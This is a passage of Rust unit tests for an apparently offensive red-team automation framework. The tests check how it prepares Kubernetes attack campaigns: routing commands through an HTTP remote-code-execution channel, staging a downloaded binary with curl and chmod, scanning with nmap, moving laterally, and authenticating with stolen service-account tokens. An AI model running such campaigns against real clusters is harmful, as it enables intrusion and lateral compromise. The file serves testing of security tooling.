            &exploit,
            &sample_event(r#"{"command":"id","output":"uid=0(root)\n"}"#),
        )
        .expect("successful exploit effect should be parsed");
    let rce = processing
        .updates
        .new_relations
        .iter()
        .find_map(|relation| relation.as_any().downcast_ref::<RceCanExec>())
        .expect("successful exploit should create an RCE channel");
    assert_eq!(rce.envelope.as_deref(), Some(envelope.as_str()));
    assert_eq!(
        rce.output_transform,
        Some(OutputTransformKind::JsonField {
            field: "output".to_string()
        })
    );
    campaign.apply_facts(&processing.updates);

    let routed = campaign
        .prepare_action(
            action_request(&target_id, None),
            &minimal_armory("test-ttp"),
        )
        .expect("subsequent action should route through the HTTP RCE channel");
    assert_eq!(routed.exec_chain, vec![source_id, target_id]);
    assert!(routed.procedure.command.starts_with("curl "));
    assert!(routed.procedure.command.contains("/api/v1/diagnostics/run"));
    assert!(
        routed.procedure.command.contains(r#"{"command": "id"}"#),
        "unexpected routed command: {}",
        routed.procedure.command
    );
    assert!(!routed.procedure.command.contains("kubectl exec"));
    assert_eq!(
        routed.output_transform,
        Some(OutputTransformKind::JsonField {
            field: "output".to_string()
        })
    );
}

#[test]
fn abstract_http_rce_rejects_unexpected_success_body_before_writing_exec_edge() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let source = Pod::new("agent-worker", "agent-system");
    let source_id = source.entity_id().0.clone();
    campaign.entities.insert_typed(source);
    push_exec_edge(&mut campaign, BUILTIN_C2_ID, &source_id);

    let mut target = Pod::new("wrong-target.10-0-1-131", "agent-system");
    target.system.ips.push("10.0.1.131".parse().unwrap());
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);

    let mut ttps = curl_armory().ttps().to_vec();
    ttps.push(Ttp {
        params: vec![
            TtpParam {
                name: "TARGET".to_string(),
                param_type: "string".to_string(),
                description: String::new(),
                required: true,
                default: "${TARGET.IP}".to_string(),
                options: vec![],
            },
            TtpParam {
                name: "CMD".to_string(),
                param_type: "string".to_string(),
                description: String::new(),
                required: true,
                default: "id".to_string(),
                options: vec![],
            },
        ],
        effects: vec!["rce.can-exec(${SRC}, ${TARGET_ID})".to_string()],
        procedures: vec![Procedure {
            tool: Some("curl".to_string()),
            run_on_target: Some(false),
            http_request: Some(serde_json::json!({
                "method": "POST",
                "url": "http://${TARGET}:8080/api/v1/diagnostics/run",
                "body": r#"{"command": {{ CMD | json_encode }}}"#,
                "response_output_field": "output"
            })),
            ..Procedure::new("curl", "")
        }],
        ..Ttp::new(
            "exploit-oopservability-agent-rce",
            "Exploit Oopservability Agent RCE",
            "Lateral Movement",
        )
    });
    let armory = Armory::from_ttps(ttps);

    let exploit = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "exploit-oopservability-agent-rce".to_string(),
                target_id,
                exec_system_id: None,
                auth_identity_id: None,
                procedure_id: None,
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("abstract HTTP exploit should be prepared");

    let processing = campaign
        .on_ttp_executed(&exploit, &sample_event("not found"))
        .expect("unexpected response bodies should be classified as execution failures");

    assert!(!processing.effective_success);
    assert!(processing.updates.new_relations.is_empty());
    assert!(processing.effective_fail_reason.contains("not valid JSON"));
}

#[test]
fn envelope_less_rce_channel_fails_instead_of_falling_back_to_kubectl() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let source = Pod::new("source", "default");
    let source_id = source.entity_id().0.clone();
    campaign.entities.insert_typed(source);
    push_exec_edge(&mut campaign, BUILTIN_C2_ID, &source_id);

    let target = Pod::new("target", "default");
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);
    push_relation(&mut campaign, &RceCanExec::new(&source_id, &target_id));

    let error = campaign
        .prepare_action(
            action_request(&target_id, None),
            &minimal_armory("test-ttp"),
        )
        .expect_err("an RCE channel without an envelope must not become kubectl exec");
    assert!(matches!(error, ExecuteActionError::NoExecChannel(_)));
}

#[test]
fn prepare_action_injects_authenticate_as_token_into_explicit_http_request() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("demo", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "sa/default/ran", &target_id);
    let auth_identity_id = insert_test_auth_service_account(&mut campaign);

    let mut ttps = curl_armory().ttps().to_vec();
    ttps.push(Ttp {
        procedures: vec![Procedure {
            tool: Some("curl".to_string()),
            http_request: Some(serde_json::json!({
                "authentication": "${K8S_AUTH}",
                "method": "POST",
                "url": "https://k8s-api.local/ssrr",
                "headers": {"Content-Type": "application/json"},
                "body": "{\"kind\":\"SelfSubjectRulesReview\"}",
                "use_ca": false
            })),
            ..Procedure::new("http-request", "")
        }],
        ..Ttp::new("authenticated-http", "Authenticated HTTP", "Discovery")
    });
    let armory = Armory::from_ttps(ttps);

    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "authenticated-http".to_string(),
                target_id,
                exec_system_id: None,
                auth_identity_id: Some(auth_identity_id.clone()),
                procedure_id: Some("http-request".to_string()),
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("Authenticate As should materialize the HTTP bearer header");

    assert_eq!(
        exec.auth_identity_id.as_deref(),
        Some(auth_identity_id.as_str())
    );
    assert!(exec
        .procedure
        .command
        .contains("Authorization: Bearer header.payload.signature"));
    assert!(!exec.procedure.command.contains("--token"));
    assert!(!exec.args.contains_key("TOKEN"));
    assert!(!exec.args.contains_key("K8S_AUTH"));
}

#[test]
fn structured_http_request_resolves_tera_url_branches_before_materialization() {
    let mut request = serde_json::json!({
        "url": "{% if CLUSTER_ROLE %}https://cluster.example/clusterroles{% elif ALL_NS %}https://cluster.example/roles{% else %}https://cluster.example/namespaces/${NS}/roles{% endif %}"
    });
    let args = HashMap::from([
        ("CLUSTER_ROLE".to_string(), "false".to_string()),
        ("ALL_NS".to_string(), "false".to_string()),
        ("NS".to_string(), "default".to_string()),
    ]);

    ground_json_value(&mut request, &args);

    assert_eq!(
        request["url"],
        "https://cluster.example/namespaces/default/roles"
    );
}

#[test]
fn prepare_action_keeps_explicit_http_request_native_for_active_kubeconfig() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let target_id = campaign
        .entities
        .values::<K8sCluster>()
        .next()
        .expect("cluster")
        .entity_id()
        .0;
    let mut credential = K8sCredential::new("https://cluster.example").with_name("operator");
    credential.active = true;
    let credential_id = credential.entity_id().0;
    campaign.entities.insert_typed(credential);

    let armory = Armory::from_ttps(vec![Ttp {
        procedures: vec![Procedure {
            http_request: Some(serde_json::json!({
                "authentication": "${K8S_AUTH}",
                "method": "POST",
                "url": "https://cluster.example/apis/authorization.k8s.io/v1/selfsubjectrulesreviews",
                "headers": {"Content-Type": "application/json"},
                "body": "{\"kind\":\"SelfSubjectRulesReview\"}"
            })),
            ..Procedure::new("http-request", "")
        }],
        ..Ttp::new("authenticated-http", "Authenticated HTTP", "Discovery")
    }]);
    let request = ExecuteActionRequest {
        participant: None,
        action_id: "authenticated-http".to_string(),
        target_id,
        exec_system_id: None,
        auth_identity_id: Some(credential_id.clone()),
        procedure_id: Some("http-request".to_string()),
        args: HashMap::new(),
        execution_timeout_seconds: None,
        reasoning: None,
    };

    let exec = campaign
        .prepare_action(request.clone(), &armory)
        .expect("active kubeconfig should retain the native HTTP request");

    assert_eq!(
        exec.auth_identity_id.as_deref(),
        Some(credential_id.as_str())
    );
    assert!(exec.procedure.http_request.is_some());
    assert_eq!(
        exec.procedure.command,
        "POST https://cluster.example/apis/authorization.k8s.io/v1/selfsubjectrulesreviews"
    );
    assert_eq!(exec.exec_system_id, BUILTIN_C2_ID);
}

#[test]
fn prepare_action_materializes_steps_fetch_with_headers_and_chmod() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("demo", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "sa/default/ran", &target_id);

    let mut ttps = curl_armory().ttps().to_vec();
    ttps.push(Ttp {
        procedures: vec![Procedure {
            tool: Some("curl".to_string()),
            steps: Some(serde_json::json!([
                {
                    "fetch": {
                        "url": "https://k8s-api.local/download",
                        "to": "/tmp/bin",
                        "follow_redirects": true,
                        "headers": {
                            "Authorization": "Bearer abc"
                        }
                    }
                },
                {
                    "chmod": "+x /tmp/bin"
                }
            ])),
            ..Procedure::new("curl", "")
        }],
        ..Ttp::new("steps-abstract", "Steps Abstract", "Execution")
    });
    let armory = Armory::from_ttps(ttps);

    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "steps-abstract".to_string(),
                target_id,
                exec_system_id: None,
                auth_identity_id: None,
                procedure_id: Some("curl".to_string()),
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("should prepare action with abstract steps procedure");

    assert!(
        exec.procedure
            .command
            .contains("-H \"Authorization: Bearer abc\""),
        "materialized command should include fetch headers: {}",
        exec.procedure.command
    );
    assert!(
        exec.procedure.command.contains("-o '/tmp/bin'"),
        "materialized command should include fetch output path: {}",
        exec.procedure.command
    );
    assert!(
        exec.procedure.command.contains("&& chmod +x /tmp/bin"),
        "materialized command should chain chmod step: {}",
        exec.procedure.command
    );
}

#[test]
fn prepare_action_errors_when_no_exec_channel_in_graph() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("demo", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    // No exec relations added

    let armory = minimal_armory("test-ttp");
    let result = campaign.prepare_action(action_request(&target_id, None), &armory);

    assert!(
        matches!(result, Err(ExecuteActionError::NoExecChannel(_))),
        "expected NoExecChannel error, got {:?}",
        result
    );
}

#[test]
fn prepare_action_respects_caller_supplied_exec_system_id() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("demo", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    // No exec relations - would normally error, but caller supplies explicit backend

    let armory = minimal_armory("test-ttp");
    let exec = campaign
        .prepare_action(action_request(&target_id, Some("custom-backend")), &armory)
        .expect("explicit exec_system_id should bypass graph check");

    assert_eq!(exec.exec_system_id, "custom-backend");
}

#[test]
fn prepare_action_explicit_exec_source_entity_runs_from_that_system() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let source = Pod::new("entry-hall", "dungeon");
    let source_id = source.entity_id().0.clone();
    campaign.entities.insert_typed(source);
    push_exec_edge(&mut campaign, "sa/default/ran", &source_id);

    let target = Pod::new("redis.10-244-1-7", "oopservability");
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);
    push_relation(
        &mut campaign,
        &RceCanExec::new(&source_id, &target_id).with_envelope("${CMD}".to_string()),
    );

    let armory = minimal_armory("test-ttp");
    let exec = campaign
        .prepare_action(action_request(&target_id, Some(&source_id)), &armory)
        .expect("explicit source entity should be used as execution target");

    assert_eq!(exec.exec_system_id, BUILTIN_C2_ID);
    assert_eq!(
        exec.target_id, target_id,
        "semantic target must be the requested target"
    );
    assert_eq!(
        exec.exec_entity(),
        source_id,
        "physical exec entity must be the supplied source"
    );
    assert_eq!(
        exec.args.get("TARGET_ID").map(String::as_str),
        Some(target_id.as_str())
    );
}

#[test]
fn lateral_action_uses_selected_session_without_a_preexisting_target_path() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    // The selected source is only partially identified, but its live session is
    // sufficient to execute a source-side action.
    let mut source = Pod::new("source", "?");
    let source_id = source.entity_id().0.clone();
    source.system.sessions.push(SessionInfo {
        id: "listener-session".to_string(),
        kind: "tcp".to_string(),
        port: Some(4444),
        status: SessionStatus::Active,
    });
    campaign.entities.insert_typed(source);

    // There is deliberately no execution edge from source to target. The
    // lateral action runs from source in order to create that edge.
    let target = Pod::new("target", "remote");
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);

    let armory = Armory::from_ttps(vec![Ttp {
        effects: vec!["rce.can-exec(${src}, ${TARGET_ID})".to_string()],
        procedures: vec![Procedure::new("shell", "id")],
        ..Ttp::new("lateral-test", "Lateral Test", "Lateral Movement")
    }]);

    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "lateral-test".to_string(),
                target_id: target_id.clone(),
                exec_system_id: Some(source_id.clone()),
                auth_identity_id: None,
                procedure_id: None,
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("should prepare lateral action");

    assert_eq!(exec.exec_system_id, "session/listener-session");
    assert_eq!(exec.exec_entity(), source_id);
    let effect = exec.ttp.effects.first().expect("effect should exist");
    assert!(
        !effect.contains("${src}"),
        "lowercase src should be grounded, got: {}",
        effect
    );
    assert!(
        effect.contains(&source_id),
        "effect should include explicit source id, got: {}",
        effect
    );
}

#[test]
fn prepare_action_lateral_movement_uses_explicit_source_without_existing_target_edge() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let source = Pod::new("agent-worker-hhkrp", "agent-system");
    let source_id = source.entity_id().0.clone();
    campaign.entities.insert_typed(source);
    push_exec_edge(&mut campaign, "sa/default/ran", &source_id);

    let target = Pod::new("oopservability-redis.10-0-0-182", "oopservability");
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);

    let armory = Armory::from_ttps(vec![Ttp {
        effects: vec!["rce.can-exec(${SRC}, ${TARGET_ID})".to_string()],
        procedures: vec![Procedure::new("shell", "id")],
        ..Ttp::new("lateral-test", "Lateral Test", "Lateral Movement")
    }]);

    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "lateral-test".to_string(),
                target_id: target_id.clone(),
                exec_system_id: Some(source_id.clone()),
                auth_identity_id: None,
                procedure_id: None,
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("lateral movement must not require an existing target execution edge");

    assert_eq!(exec.exec_system_id, BUILTIN_C2_ID);
    assert_eq!(exec.exec_entity(), source_id);
    assert_eq!(exec.target_id, target_id);
    assert_eq!(
        exec.ttp.effects,
        vec![format!("rce.can-exec({}, {})", source_id, target_id)]
    );
}

// ---------------------------------------------------------------------------
// command-not-found → binary absent tests
// ---------------------------------------------------------------------------

fn nmap_exec_ttp(target_id: &str) -> ExecTtp {
    ExecTtp {
        participant: None,
        id: "cmd-nmap".to_string(),
        ttp: Ttp {
            description: "scan".to_string(),
            ..Ttp::new("network-scan", "Network Scan", "Discovery")
        },
        procedure: Procedure::new("nmap", "nmap -sT -sV -F 10.244.0.0/24"),
        operation: c2::ExecutionOperation::Shell {
            command: "nmap -sT -sV -F 10.244.0.0/24".to_string(),
        },
        args: HashMap::new(),
        target_id: target_id.to_string(),
        exec_chain: vec![target_id.to_string()],
        exec_system_id: target_id.to_string(),
        execution_environment: Some(ran_domain::ExecutionEnvironment {
            system_id: Some(target_id.to_string()),
            tool: Some("nmap".into()),
            auth_identity_id: None,
        }),
        transport_environment: None,
        auth_identity_id: None,
        started_at_ms: 0,
        execution_timeout_seconds: c2::DEFAULT_EXECUTION_TIMEOUT_SECONDS,
        output_transform: None,
        is_cleanup: false,
        reasoning: String::new(),
    }
}

fn command_not_found_event() -> TtpExecuted {
    TtpExecuted {
        id: "evt-1".to_string(),
        success: false,
        results: vec![],
        exit_code: 1,
        fail_reason: "command terminated with non-zero exit code: error executing command \
            [/bin/sh -lc nmap -sT -sV -F 10.244.0.0/24], exit code 127"
            .to_string(),
        session_connected: None,
    }
}

#[test]
fn command_not_found_marks_binary_absent_on_exec_system() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));
    let pod = Pod::new("demo", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);

    let cmd = nmap_exec_ttp(&target_id);
    let event = command_not_found_event();

    campaign.on_ttp_executed(&cmd, &event).unwrap();

    let sys = campaign.get_system_entity(&target_id).unwrap();
    assert_eq!(
        sys.entity().system().has_binary("nmap"),
        ran_domain::BinaryPresence::Absent,
        "nmap should be marked Absent after exit code 127"
    );
}

#[test]
fn command_not_found_in_output_with_exit_zero_marks_binary_absent_and_fails_step() {
    // Regression: some shells (busybox sh) swallow the exit code and return 0
    // even when the binary is missing. The "not found" message appears in the
    // results instead of fail_reason, and event.success = true.
    // The step must still be recorded as failed and the binary marked Absent.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));
    let pod = Pod::new("redis-pod", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);

    let mut cmd = nmap_exec_ttp(&target_id);
    cmd.procedure.tool = Some("curl".to_string());
    cmd.execution_environment.as_mut().unwrap().tool = Some("curl".into());
    cmd.procedure.command = "curl -XPOST http://k8s-api/...".to_string();

    let event = TtpExecuted {
        id: "evt-1".to_string(),
        success: true,
        exit_code: 0,
        results: vec!["sh: 1: curl: not found".to_string()],
        fail_reason: String::new(),
        session_connected: None,
    };

    let processing = campaign.on_ttp_executed(&cmd, &event).unwrap();

    assert!(!processing.effective_success, "step must be marked failed");
    let record = campaign.get_execution_records().last().unwrap();
    assert!(!record.success, "execution record must show failure");

    let sys = campaign.get_system_entity(&target_id).unwrap();
    assert_eq!(
        sys.entity().system().has_binary("curl"),
        ran_domain::BinaryPresence::Absent,
        "curl must be marked Absent when 'not found' appears in output at exit 0"
    );
}

#[test]
fn nsenter_denial_in_output_with_exit_zero_fails_action() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));
    let pod = Pod::new("redis-pod", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);

    let cmd = nmap_exec_ttp(&target_id);
    let event = TtpExecuted {
        id: "evt-1".to_string(),
        success: true,
        exit_code: 0,
        results: vec![
            "nsenter: reassociate to namespace 'ns/uts' failed: Operation not permitted"
                .to_string(),
        ],
        fail_reason: String::new(),
        session_connected: None,
    };

    let processing = campaign.on_ttp_executed(&cmd, &event).unwrap();

    assert!(!processing.effective_success);
    assert_eq!(
        processing.effective_fail_reason,
        "nsenter could not reassociate to the requested namespace: operation not permitted"
    );
    let record = campaign.get_execution_records().last().unwrap();
    assert!(!record.success, "execution record must show failure");
    assert_eq!(record.exec_system_id, target_id);
}

#[test]
fn redis_lua_error_in_output_with_exit_zero_fails_lateral_movement() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));
    let pod = Pod::new("redis-pod", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);

    let mut cmd = nmap_exec_ttp(&target_id);
    cmd.ttp.tactic = "Lateral Movement".to_string();
    cmd.ttp.effects = vec![format!("rce.can-exec(sys, {})", target_id)];
    cmd.procedure.tool = Some("redis-cli".to_string());
    cmd.procedure.command = "redis-cli EVAL ...".to_string();

    let event = TtpExecuted {
        id: "evt-1".to_string(),
        success: true,
        exit_code: 0,
        results: vec![concat!(
            "ERR Error running script (call to f_07b9e22467eef613fa9f78e46ef968477b9990c8):\n",
            "@enable_strict_lua:15: user_script:1: Script attempted to access nonexistent global variable 'io'"
        )
        .to_string()],
        fail_reason: String::new(),
        session_connected: None,
    };

    let processing = campaign.on_ttp_executed(&cmd, &event).unwrap();

    assert!(
        !processing.effective_success,
        "Redis Lua error must fail the action"
    );
    assert_eq!(
        processing.effective_fail_reason,
        "Redis Lua script execution failed"
    );
    assert!(
        campaign
            .get_execution_records()
            .last()
            .is_some_and(|record| !record.success),
        "execution record must show failure"
    );
    assert!(
        !campaign.entity_has_relation(&target_id, "rce.can-exec"),
        "a failed exploit must not create an execution edge"
    );
}

#[test]
fn kubectl_usage_error_in_output_with_exit_zero_fails_action() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));
    let pod = Pod::new("runner", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);

    let cmd = sample_exec_ttp(&target_id, vec!["k8s.serviceaccount"]);
    let event = sample_event(
        "error: Unexpected args: [apiVersion: monitoring.coreos.com/v1 kind: ServiceMonitor]\nSee 'kubectl apply -h' for help and examples",
    );

    let processing = campaign.on_ttp_executed(&cmd, &event).unwrap();

    assert!(!processing.effective_success);
    assert_eq!(
        processing.effective_fail_reason,
        "kubectl rejected the supplied arguments"
    );
}

#[test]
fn generic_missing_tool_failure_preserves_known_absolute_binary_path() {
    use ran_domain::BinaryPresence;
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));
    let mut pod = Pod::new("demo", "default");
    pod.system.set_binary("wget", "/usr/bin/wget");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);

    let mut cmd = nmap_exec_ttp(&target_id);
    // Grounded http_request variants retain the concrete implementation in
    // `tool` after the structured request has been materialized.
    cmd.procedure.tool = Some("wget".to_string());
    cmd.procedure.command = "wget -qO- https://example.test".to_string();
    let event = command_not_found_event();

    campaign.on_ttp_executed(&cmd, &event).unwrap();

    // A generic exit-code report does not identify the path that failed. It
    // cannot disprove the known absolute path.
    let sys = campaign.get_system_entity(&target_id).unwrap();
    assert_eq!(
        sys.entity().system().has_binary("wget"),
        BinaryPresence::Present("/usr/bin/wget".to_string()),
        "ambiguous missing-tool evidence must preserve a known absolute path"
    );
}

#[test]
fn bare_name_failure_preserves_known_nonstandard_binary_path() {
    use ran_domain::BinaryPresence;
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));
    let mut pod = Pod::new("demo", "default");
    pod.system.set_binary("kubectl", "/tmp/kubectl");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);

    let mut cmd = nmap_exec_ttp(&target_id);
    cmd.procedure = Procedure::new(
        "bash",
        r#"bash -c "kubectl -n agent-system get serviceaccounts -o yaml""#,
    );
    let event = TtpExecuted {
        id: "evt-1".to_string(),
        success: false,
        exit_code: 127,
        results: vec!["bash: kubectl: command not found".to_string()],
        fail_reason: String::new(),
        session_connected: None,
    };

    campaign.on_ttp_executed(&cmd, &event).unwrap();

    let sys = campaign.get_system_entity(&target_id).unwrap();
    assert_eq!(
        sys.entity().system().has_binary("kubectl"),
        BinaryPresence::Present("/tmp/kubectl".to_string())
    );
}

#[test]
fn exact_known_path_failure_marks_binary_absent() {
    use ran_domain::BinaryPresence;
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));
    let mut pod = Pod::new("demo", "default");
    pod.system.set_binary("kubectl", "/tmp/kubectl");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);

    let mut cmd = nmap_exec_ttp(&target_id);
    cmd.procedure = Procedure::new("shell", "/tmp/kubectl get pods");
    let event = TtpExecuted {
        id: "evt-1".to_string(),
        success: false,
        exit_code: 127,
        results: vec!["/bin/sh: /tmp/kubectl: not found".to_string()],
        fail_reason: String::new(),
        session_connected: None,
    };

    campaign.on_ttp_executed(&cmd, &event).unwrap();

    let sys = campaign.get_system_entity(&target_id).unwrap();
    assert_eq!(
        sys.entity().system().has_binary("kubectl"),
        BinaryPresence::Absent
    );
}

#[test]
fn command_not_found_marks_binary_absent_when_target_is_non_system_entity() {
    // Regression: when the target is a ServiceAccount (not a system entity),
    // the absent binary must be recorded on the pod that physically ran the command
    // (exec_chain), not silently dropped.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));
    let pod = Pod::new("runner", "default");
    let pod_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);

    let sa_id = "ns/default/sa/my-sa".to_string();
    let mut cmd = nmap_exec_ttp(&sa_id);
    cmd.exec_chain = vec![pod_id.clone()];
    cmd.execution_environment.as_mut().unwrap().system_id = Some(pod_id.clone());

    let event = command_not_found_event();
    campaign.on_ttp_executed(&cmd, &event).unwrap();

    let sys = campaign.get_system_entity(&pod_id).unwrap();
    assert_eq!(
        sys.entity().system().has_binary("nmap"),
        ran_domain::BinaryPresence::Absent,
        "absent binary must be recorded on the executing pod even when target is a SA"
    );
}

// ---------------------------------------------------------------------------
// binary grounding in hop-wrapped commands
// ---------------------------------------------------------------------------

/// Build an armory with a single TTP whose command uses a named binary.
fn armory_with_command(ttp_id: &str, command: &str, tool: Option<&str>) -> Armory {
    Armory::from_ttps(vec![Ttp {
        procedures: vec![Procedure {
            tool: tool.map(str::to_string),
            ..Procedure::new("shell", command)
        }],
        ..Ttp::new(ttp_id, "Test TTP", "Discovery")
    }])
}

#[test]
fn kubernetes_authentication_is_grounded_from_auth_identity_only() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let target = Pod::new("victim", "default");
    let target_id = target.entity_id().0;
    campaign.entities.insert_typed(target);
    push_exec_edge(&mut campaign, "sa/default/ran", &target_id);
    let auth_identity_id = insert_test_auth_service_account(&mut campaign);
    let armory = armory_with_command("test-ttp", "kubectl ${K8S_AUTH} get pods", Some("kubectl"));

    let mut request = action_request(&target_id, None);
    request.auth_identity_id = Some(auth_identity_id.clone());
    let exec = campaign
        .prepare_action(request, &armory)
        .expect("Authenticate As ServiceAccount should prepare");

    assert_eq!(
        exec.auth_identity_id.as_deref(),
        Some(auth_identity_id.as_str())
    );
    assert!(exec
        .procedure
        .command
        .contains("--token header.payload.signature"));
    assert!(!exec.args.contains_key("TOKEN"));
    assert!(!exec.args.contains_key("K8S_AUTH"));
}

fn kubernetes_copy_request(
    target_id: &str,
    auth_identity_id: &str,
    source: &str,
    destination: &str,
) -> ExecuteActionRequest {
    ExecuteActionRequest {
        participant: None,
        action_id: "upload-tool-or-file-via-k8s".to_string(),
        target_id: target_id.to_string(),
        exec_system_id: None,
        auth_identity_id: Some(auth_identity_id.to_string()),
        procedure_id: Some("kubectl".to_string()),
        args: HashMap::from([
            ("SRC_PATH".to_string(), source.to_string()),
            ("DST_PATH".to_string(), destination.to_string()),
            ("POD_NAME".to_string(), target_id.to_string()),
        ]),
        execution_timeout_seconds: None,
        reasoning: None,
    }
}

#[test]
fn kubernetes_copy_grounds_pod_namespace_and_local_source() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("agent-worker-fxrdg", "agent-system");
    let target_id = pod.entity_id().0;
    campaign.entities.insert_typed(pod);
    let auth_identity_id = insert_test_auth_service_account(&mut campaign);

    let exec = campaign
        .prepare_action(
            kubernetes_copy_request(
                &target_id,
                &auth_identity_id,
                "/opt/tools/nmap",
                "/tmp/nmap",
            ),
            &repository_armory(),
        )
        .expect("local Kubernetes copy should prepare");

    assert_eq!(
        exec.auth_identity_id.as_deref(),
        Some(auth_identity_id.as_str())
    );
    assert_eq!(
        exec.args.get("POD_NAME").map(String::as_str),
        Some("agent-worker-fxrdg")
    );
    assert_eq!(
        exec.args.get("NAMESPACE").map(String::as_str),
        Some("agent-system")
    );
    assert!(exec.procedure.command.contains("src=/opt/tools/nmap"));
    assert!(exec.procedure.command.contains("destination=/tmp/nmap"));
    assert!(exec.procedure.command.contains("pod=agent-worker-fxrdg"));
    assert!(exec.procedure.command.contains("namespace=agent-system"));
    assert!(exec.procedure.command.contains(
        "kubectl --kubeconfig \"$KUBECONFIG\" cp --namespace \"$namespace\" -- \"$src\" \"$remote\""
    ));
    assert!(matches!(
        exec.operation,
        ExecutionOperation::KubernetesCommand { .. }
    ));
    assert!(!exec.procedure.command.contains("header.payload.signature"));
    assert!(!exec
        .args
        .values()
        .any(|value| value.contains("header.payload.signature")));
}

#[test]
fn kubernetes_copy_downloads_http_source_to_cleaned_up_temporary_file() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("agent-worker-fxrdg", "agent-system");
    let target_id = pod.entity_id().0;
    campaign.entities.insert_typed(pod);
    let auth_identity_id = insert_test_auth_service_account(&mut campaign);

    let exec = campaign
        .prepare_action(
            kubernetes_copy_request(
                &target_id,
                &auth_identity_id,
                "https://github.com/example/tool/archive/main.zip",
                "/tmp/main.zip",
            ),
            &repository_armory(),
        )
        .expect("HTTP Kubernetes copy should prepare");

    let command = &exec.procedure.command;
    assert!(command.contains("mktemp"));
    assert!(command.contains("trap 'rm -f -- \"$tmp\"' EXIT HUP INT TERM"));
    assert!(command.contains("curl --fail --location --silent --show-error"));
    assert!(command.contains("--output \"$tmp\""));
    assert!(command.contains(
        "kubectl --kubeconfig \"$KUBECONFIG\" cp --namespace \"$namespace\" -- \"$tmp\" \"$remote\""
    ));
    assert!(!command.contains(
        "kubectl --kubeconfig \"$KUBECONFIG\" cp --namespace \"$namespace\" -- https://"
    ));
    assert!(!command.contains("header.payload.signature"));
}

#[test]
fn kubernetes_copy_rejects_malformed_input_before_execution_without_exposing_secrets() {
    let invalid = [
        ("", "/tmp/nmap"),
        ("/opt/tools/nmap", ""),
        ("/opt/tools/nmap", "tmp/nmap"),
        ("/opt/tools/nmap", "/tmp/../nmap"),
        ("https://", "/tmp/nmap"),
        ("ftp://example.test/nmap", "/tmp/nmap"),
        ("https://user:password@example.test/nmap", "/tmp/nmap"),
    ];

    for (source, destination) in invalid {
        let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
        let pod = Pod::new("agent-worker-fxrdg", "agent-system");
        let target_id = pod.entity_id().0;
        campaign.entities.insert_typed(pod);
        let auth_identity_id = insert_test_auth_service_account(&mut campaign);
        let request = kubernetes_copy_request(&target_id, &auth_identity_id, source, destination);

        let error = campaign
            .prepare_action(request.clone(), &repository_armory())
            .expect_err("invalid Kubernetes copy input must fail during preparation");
